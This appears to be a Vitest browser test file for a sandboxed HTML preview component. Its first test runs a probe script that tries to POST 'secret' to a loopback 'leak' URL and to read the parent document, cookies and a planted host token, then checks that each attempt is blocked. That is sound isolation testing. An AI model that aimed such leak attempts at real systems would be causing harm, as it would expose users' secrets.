import React, { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { i18n } from "@/i18n/i18next";
import type { PreviewAssetReader } from "./bundle";
import { FileHtmlPreview } from "./index.web";

function createMemoryReader(files: Record<string, string | Uint8Array>): PreviewAssetReader {
  const encoder = new TextEncoder();
  return {
    async readFile(cwd, path) {
      const key = `${cwd.replace(/\/+$/, "")}/${path.replace(/^\/+/, "")}`;
      const entry = files[key];
      if (entry === undefined) throw new Error(`ENOENT: ${key}`);
      return {
        bytes: typeof entry === "string" ? encoder.encode(entry) : entry,
      };
    },
  };
}

let root: Root;
let container: HTMLDivElement;

beforeEach(async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  await i18n.changeLanguage("en");
  container = document.createElement("div");
  container.style.width = "390px";
  container.style.height = "720px";
  container.style.display = "flex";
  document.body.appendChild(container);
  root = createRoot(container);
});

afterEach(async () => {
  act(() => root.unmount());
  container.remove();
  await i18n.changeLanguage("en");
  vi.unstubAllGlobals();
});

async function waitForIframe(testId = "file-html-preview"): Promise<HTMLIFrameElement> {
  let iframe: HTMLIFrameElement | null = null;
  await expect
    .poll(() => {
      iframe = container.querySelector<HTMLIFrameElement>(`[data-testid="${testId}"]`);
      return iframe?.getAttribute("src") ?? "";
    })
    .toMatch(/^(?:data:text\/html|blob:)/);
  return iframe!;
}

describe("FileHtmlPreview (browser)", () => {
  it("runs local CSS, deferred JS, ES modules, local fetch/XHR, and ephemeral storage while keeping isolation", async () => {
    window.localStorage.setItem("paseo-host-secret", "secret-token");
    window.localStorage.removeItem("proto-state");

    const reports: Record<string, unknown>[] = [];
    const onMessage = (event: MessageEvent) => {
      if (typeof event.data === "object" && event.data !== null && "previewProbe" in event.data) {
        reports.push(event.data.previewProbe as Record<string, unknown>);
      }
    };
    window.addEventListener("message", onMessage);

    try {
      const reader = createMemoryReader({
        "/repo/proto/styles.css": "h1 { color: rgb(12, 74, 110); }",
        "/repo/proto/deferred.js": `window.__deferredOk = document.getElementById("title")?.textContent === "Hub";`,
        "/repo/proto/preview/helper.js": `export const msg = "ESM OK";`,
        "/repo/proto/preview/main.js": `
          import { msg } from "./helper.js";
          const fetchPayload = await fetch("./data.json").then((r) => r.json());
          const xhrText = await new Promise((resolve) => {
            const xhr = new XMLHttpRequest();
            xhr.open("GET", "./note.txt");
            xhr.onload = () => resolve(xhr.responseText);
            xhr.send();
          });
          let remoteBlocked = false;
          try {
            await fetch("https://127.0.0.1:1/leak", { method: "POST", body: "secret" });
          } catch {
            remoteBlocked = true;
          }
          let parentBlocked = false;
          try {
            void window.parent.document.body;
          } catch {
            parentBlocked = true;
          }
          let cookieBlocked = false;
          try {
            void document.cookie;
          } catch {
            cookieBlocked = true;
          }
          const hostSecretSeen = localStorage.getItem("paseo-host-secret");
          localStorage.setItem("proto-state", "saved");
          const localStorageValue = localStorage.getItem("proto-state");
          const headingColor = getComputedStyle(document.getElementById("title")).color;
          window.parent.postMessage({
            previewProbe: {
              headingColor,
              deferredOk: window.__deferredOk === true,
              esm: msg,
              fetchTitle: fetchPayload.title,
              xhrText,
              remoteBlocked,
              parentBlocked,
              cookieBlocked,
              hostSecretSeen,
              localStorageValue,
            },
          }, "*");
        `,
        "/repo/proto/data.json": JSON.stringify({ title: "Fetch OK" }),
        "/repo/proto/note.txt": "XHR OK",
      });

      const html = `<!doctype html>
<html>
<head>
  <link rel="stylesheet" href="styles.css">
  <script src="deferred.js" defer></script>
</head>
<body>
  <h1 id="title">Hub</h1>
  <script type="module" src="preview/main.js"></script>
</body>
</html>`;

      act(() => {
        root.render(
          <FileHtmlPreview
            html={html}
            filePath="proto/index.html"
            workspaceRoot="/repo"
            client={reader}
            testID="file-html-preview"
          />,
        );
      });

      const iframe = await waitForIframe();
      expect(iframe.getAttribute("sandbox")).toBe("allow-scripts");
      expect(iframe.contentDocument).toBeNull();

      await expect.poll(() => reports.length, { timeout: 5000 }).toBe(1);
      expect(reports[0]).toEqual({
        headingColor: "rgb(12, 74, 110)",
        deferredOk: true,
        esm: "ESM OK",
        fetchTitle: "Fetch OK",
        xhrText: "XHR OK",
        remoteBlocked: true,
        parentBlocked: true,
        cookieBlocked: true,
        hostSecretSeen: null,
        localStorageValue: "saved",
      });
      expect(window.localStorage.getItem("proto-state")).toBeNull();
    } finally {
      window.removeEventListener("message", onMessage);
      window.localStorage.removeItem("paseo-host-secret");
    }
  });

  it("shows subpage navigation bar and returns to the root file when a linked HTML page is clicked", async () => {
    const reader = createMemoryReader({
      "/repo/proto/detail.html": "<!doctype html><html><body><h1>Detail</h1></body></html>",
    });
    const html = `<!doctype html><html><body>
      <a href="detail.html">Next</a>
      <script>
        window.addEventListener("load", function () {
          setTimeout(function () { document.querySelector("a").click(); }, 0);
        });
      </script>
    </body></html>`;

    act(() => {
      root.render(
        <FileHtmlPreview
          html={html}
          filePath="proto/index.html"
          workspaceRoot="/repo"
          client={reader}
          testID="file-html-preview"
        />,
      );
    });

    await expect
      .poll(() => container.querySelector('[data-testid="html-preview-subpage-bar"]')?.textContent)
      .toContain("proto/detail.html");

    const backButton = container.querySelector<HTMLElement>('[data-testid="html-preview-back"]');
    expect(backButton).not.toBeNull();
    act(() => backButton!.click());

    await expect
      .poll(() => container.querySelector('[data-testid="html-preview-subpage-bar"]'))
      .toBeNull();
  });

  it("surfaces failed external resource loads in the dismissible issue banner", async () => {
    const reader = createMemoryReader({});
    const html = `<!doctype html><html><head>
      <script src="https://127.0.0.1:1/lib.js"></script>
    </head><body><h1>Empty</h1></body></html>`;

    act(() => {
      root.render(
        <FileHtmlPreview
          html={html}
          filePath="index.html"
          workspaceRoot="/repo"
          client={reader}
          testID="file-html-preview"
        />,
      );
    });

    await expect
      .poll(
        () =>
          container.querySelector('[data-testid="html-preview-issue-banner"]')?.textContent ?? "",
        { timeout: 5000 },
      )
      .toContain("127.0.0.1:1");

    const dismissButton = container.querySelector<HTMLElement>(
      '[data-testid="html-preview-dismiss-issue"]',
    );
    expect(dismissButton).not.toBeNull();
    act(() => dismissButton!.click());

    await expect
      .poll(() => container.querySelector('[data-testid="html-preview-issue-banner"]'))
      .toBeNull();
  });
});
